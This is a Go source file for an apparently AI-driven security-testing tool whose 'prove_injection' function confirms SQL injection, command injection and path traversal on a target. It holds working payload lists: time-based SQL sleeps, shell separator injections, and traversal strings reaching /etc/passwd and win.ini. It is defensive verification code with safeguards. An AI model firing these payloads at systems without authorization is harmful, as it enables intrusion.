package tools

import (
	"cmp"
	"context"
	"encoding/json"
	"fmt"
	"html"
	"net/url"
	"regexp"
	"strings"
	"time"

	"osm/internal/evidence"
)

// prove_injection proves that a value reaches the database, the server's shell or its files. osm writes every payload
// itself: they compare two numbers, multiply two numbers, wait, or read a file every system has. None changes anything.

const injectionSchema = `{"type": "function", "function": {"name": "prove_injection", "description": "Prove SQL injection, command execution or file reading. Put {{osm}} right after a value that works, e.g. /items?id=3{{osm}} or ?sort=name{{osm}} (kind sql, command) or in place of a file name, e.g. /view?file={{osm}} (kind file): osm tries its own harmless payloads there, up to 45 requests, also blind ones by time. Such a bug only counts once this says PROVEN.", "parameters": {"type": "object", "properties": {"kind": {"type": "string", "enum": ["sql", "command", "file"]}, "account": {"type": "string", "description": "account, or anonymous"}, "method": {"type": "string"}, "url": {"type": "string"}, "body": {"type": "string", "description": "JSON, form or XML"}}, "required": ["kind", "account", "url"]}}}`

const slowBy = 4 // seconds a blind payload waits

type tookKey struct{} // context: where request puts how long the target took, without osm's own waiting

type injection struct {
	t            *Tools
	ctx          context.Context
	a            Account
	method       string
	url, body    string
	sent         int
	lastU, lastB string
	last         string // the answer to it
	took         time.Duration
}

// send puts payload where the marker is. page: the status and the body, without the payload and what changes by itself.
func (i *injection) send(payload string) (page string) {
	u, b, _ := place(i.url, i.body, payload)
	i.lastU, i.lastB, i.took = u, b, 0
	i.sent++
	i.last, _ = i.t.fetch(context.WithValue(i.ctx, tookKey{}, &i.took), i.a, i.method, u, b)
	page = bodyOf(i.last)
	if payload != "" {
		j, _ := json.Marshal(payload)
		for _, form := range []string{payload, html.EscapeString(payload), url.QueryEscape(payload), url.PathEscape(payload), string(j[1 : len(j)-1])} {
			page = strings.ReplaceAll(page, form, "")
		}
	}
	return status(i.last) + " " + movingRE.ReplaceAllString(page, "#")
}

// movingRE: times, tokens and counters that differ between two answers to the same request.
var movingRE = regexp.MustCompile(`\d{1,2}:\d{2}:\d{2}(\.\d+)?|\b\d+(\.\d+)? ?(ms|seconds|s)\b|\b[0-9a-fA-F-]{16,}\b|\b\d{10,}\b|[\w-]{24,}`)

func (i *injection) over() bool { return i.ctx.Err() != nil || i.t.stopped(i.url) }

// sqlEnds: how a query may go on after the value: what osm's condition is put between.
var sqlEnds = [][2]string{
	{" AND ", ""}, {"' AND ", " AND 'a'='a"}, {"%' AND ", " AND '%'='"}, {`" AND `, ` AND "a"="a`}, {"' AND ", "-- -"},
	{") AND ", " AND (1=1"}, {"') AND ", " AND ('a'='a"}, {"%') AND ", " AND ('%'='"}, {"') AND ", "-- -"}, {"')) AND ", "-- -"},
	// after a column to sort by, where a false condition makes the query fail: MySQL, MariaDB and Postgres; SQLite
	{",(CASE WHEN ", " THEN 1 ELSE (SELECT 1 UNION ALL SELECT 2) END)"}, {",(CASE WHEN ", " THEN 1 ELSE abs(-9223372036854775808) END)"},
}

// sql: a condition osm makes true or false decides what the page shows. The subselect is what only a database works out.
func (i *injection) sql() (proof, why string) {
	base := i.send("")
	if i.send("") != base {
		return i.sqlTime("the page changes by itself, so a true and a false condition can't be compared")
	}
	cond := func(e [2]string, yes bool) string {
		n := number()
		m := n
		if !yes {
			m = n + number()
		}
		return i.send(fmt.Sprintf("%s(SELECT %d)=%d%s", e[0], n, m, e[1]))
	}
	for _, e := range sqlEnds {
		if i.over() {
			return "", "stopped"
		}
		if cond(e, true) != base {
			continue
		}
		no := cond(e, false)
		if no == base {
			continue
		}
		if cond(e, true) == base && cond(e, false) == no && cond(e, true) == base && cond(e, false) == no { // six in a row is no chance
			return fmt.Sprintf("The database worked out osm's conditions: with %s(SELECT N)=N%s the page is as without it, with a false one it isn't. Three of each, with new numbers each time.", e[0], e[1]), ""
		}
	}
	return i.sqlTime("no true condition kept the page while a false one changed it. The value before {{osm}} must be one that shows a result")
}

func (i *injection) sqlTime(why string) (string, string) {
	var ps []string
	for _, q := range []string{"", "'", "')"} {
		for _, p := range []string{" AND (SELECT 1 FROM (SELECT SLEEP(%d))x)=1", " AND (SELECT 1 FROM pg_sleep(%d)) IS NOT NULL", ";WAITFOR DELAY '0:0:%d'"} {
			ps = append(ps, q+p+"-- -")
		}
	}
	if s := i.slow(ps); s != "" {
		return "The database waits as long as osm says: " + s, ""
	}
	return "", why + ", and no delay worked"
}

// slow: the first of the payloads that makes the answer wait, twice, and doesn't with a delay of 0.
func (i *injection) slow(payloads []string) string {
	i.send("")
	usual := i.took
	waits := func(p string, n int) bool {
		i.send(fmt.Sprintf(p, n))
		return i.took > usual+time.Duration(n)*time.Second-500*time.Millisecond
	}
	quick := func(p string) bool {
		i.send(fmt.Sprintf(p, 0))
		return i.took < usual+slowBy*time.Second/2
	}
	for _, p := range payloads {
		if i.over() {
			return ""
		}
		if waits(p, slowBy) && quick(p) && waits(p, slowBy+2) && quick(p) && waits(p, slowBy) {
			return fmt.Sprintf("%s took %.1f s; with 0 in place of %d, less than %d s. Three times.", fmt.Sprintf(p, slowBy), i.took.Seconds(), slowBy, slowBy/2)
		}
	}
	return ""
}

// command: the server's shell multiplies two numbers of osm's; only the product proves it, not an echo of what was sent.
func (i *injection) command() (proof, why string) {
	for _, p := range []string{";%s;", "|%s", "&&%s", "\n%s\n", "$(%s)", "`%s`", "';%s;'", `";%s;"`, "'|%s|'", `"|%s|"`, "&%s&"} {
		works := func() string {
			a, b := number(), number()
			c := fmt.Sprintf("echo osm$((%d*%d))", a, b)
			if p == "&%s&" { // Windows
				c = fmt.Sprintf("set /a %d*%d", a, b)
			}
			i.send(fmt.Sprintf(p, c))
			if strings.Contains(bodyOf(i.last), fmt.Sprint(a*b)) {
				return fmt.Sprintf("The server ran %s and answered with %d, a number osm never sent.", c, a*b)
			}
			return ""
		}
		if i.over() {
			return "", "stopped"
		}
		if works() != "" {
			if s := works(); s != "" {
				return s + " Twice, with new numbers.", ""
			}
		}
	}
	if s := i.slow([]string{";sleep %d;", "|sleep %d", "$(sleep %d)", "\nsleep %d\n", "';sleep %d;'", `";sleep %d;"`}); s != "" {
		return "The server's shell waits as long as osm says: " + s, ""
	}
	return "", "no command of osm's ran, and no delay worked"
}

var (
	passwdRE = regexp.MustCompile(`root:[^:\s]*:0:0:|cm9vdDp4OjA6MD`) // also in base64, as php://filter gives it
	winIniRE = regexp.MustCompile(`(?i); for 16-bit app support`)
)

// file: a file every system has comes back, and one that can't exist, asked for in the same way, gives nothing like it.
func (i *injection) file() (proof, why string) {
	up := strings.Repeat("../", 10)
	for _, p := range []struct{ before, name, after string }{
		{up, "etc/passwd", ""}, {"/", "etc/passwd", ""}, {strings.Repeat("....//", 10), "etc/passwd", ""}, {strings.Repeat("..%2f", 10), "etc/passwd", ""},
		{up, "etc/passwd", "\x00.png"}, {"file:///", "etc/passwd", ""}, {"php://filter/convert.base64-encode/resource=/", "etc/passwd", ""},
		{strings.Repeat(`..\`, 10), `windows\win.ini`, ""}, {"C:/", "windows/win.ini", ""},
	} {
		if i.over() {
			return "", "stopped"
		}
		re := passwdRE
		if strings.Contains(p.name, "win") {
			re = winIniRE
		}
		i.send(p.before + p.name + p.after)
		if !re.MatchString(i.last) {
			continue
		}
		u, b, got, line := i.lastU, i.lastB, i.last, re.FindString(i.last)
		i.send(p.before + p.name + fmt.Sprint(number()) + p.after)
		if re.MatchString(i.last) {
			return "", "the page shows a line of that file whatever is asked for"
		}
		i.lastU, i.lastB, i.last = u, b, got
		return fmt.Sprintf("%s came back (%s); a name that doesn't exist, asked for in the same way, gave nothing like it.", p.before+p.name, line), ""
	}
	return "", "no file outside came back"
}

var passwordRE = regexp.MustCompile(`(?i)(passw|pwd|pin|otp)\w*["']?\s*[=:>]\s*["']?[^&,"'\s]*(\{\{|%7B%7B)osm`)

var injectionClaims = map[string]string{
	"sql":     "SQL injection: %s can put conditions of their own in the database's query with %s %s",
	"command": "Command execution: %s can run commands on the target's server with %s %s",
	"file":    "File reading: %s can read files of the target's server with %s %s",
}

func (t *Tools) proveInjection(ctx context.Context, kind, name, method, rawURL, body string) Result {
	method, rawURL = strings.ToUpper(cmp.Or(method, "GET")), tidy.Replace(rawURL)
	in := method + " " + rawURL + " as " + name
	if body != "" {
		in += "\n" + body
	}
	in += "\n\nThis is a proof of kind " + kind + ": up to 45 requests with osm's own payloads, which change nothing."
	claim := injectionClaims[kind]
	probe, _, n := place(rawURL, body, "x")
	switch {
	case claim == "":
		return t.refuse(in, "kind is sql, command or file. For NoSQL, templates and others test by hand and report a lead")
	case !headerName.MatchString(method):
		return t.refuse(in, "bad method")
	case passwordRE.MatchString(rawURL + "\n" + body):
		return t.refuse(in, "not in a password: so many wrong ones could lock the account. Try the user name")
	case t.Ask == nil && writes(method, rawURL, body):
		return t.refuse(in, "it would send this up to 45 times, which may change or delete something, and there is nobody to ask. Report it as a lead")
	case n != 1:
		return t.refuse(in, "put "+marker+" once in the url or the body: after a value that works, or for a file in place of its name")
	}
	a, err := t.login(name, probe)
	if err != nil {
		return Result{Input: in, Blocked: err.Error(), Out: "(not run: " + err.Error() + ")"}
	}
	if r, ok := t.allowed(ctx, "prove_injection", in); !ok {
		return r
	}
	if method != "GET" && method != "HEAD" {
		t.changed(rawURL, body)
	}
	i, start := &injection{t: t, ctx: ctx, a: a, method: method, url: rawURL, body: body}, time.Now()
	proof, why := map[string]func() (string, string){"sql": i.sql, "command": i.command, "file": i.file}[kind]()
	v := evidence.Verdict{Claim: fmt.Sprintf(claim, name, method, rawURL), OK: proof != "", Reason: why}
	head := fmt.Sprintf("NOT PROVEN: %s (%d requests). It may still be there behind a filter: knowledge has bypasses; what you find that way is a lead", why, i.sent)
	if v.OK {
		head = "PROVEN: " + v.Claim + "\n" + proof + "\nThat is enough to report it: read no data and run nothing more there."
	}
	text := head + "\n\n--- the last request: " + method + " " + i.lastU + "\n" + i.lastB + "\n--- got\n" + t.Box.Limit(brief(i.last), 0)
	if v.OK {
		t.report(ctx, a, method, i.lastU, i.lastB, v.Claim, text)
	}
	return Result{Out: t.maskLogins(text), Input: in, Ran: true, Took: time.Since(start), Verdict: &v}
}
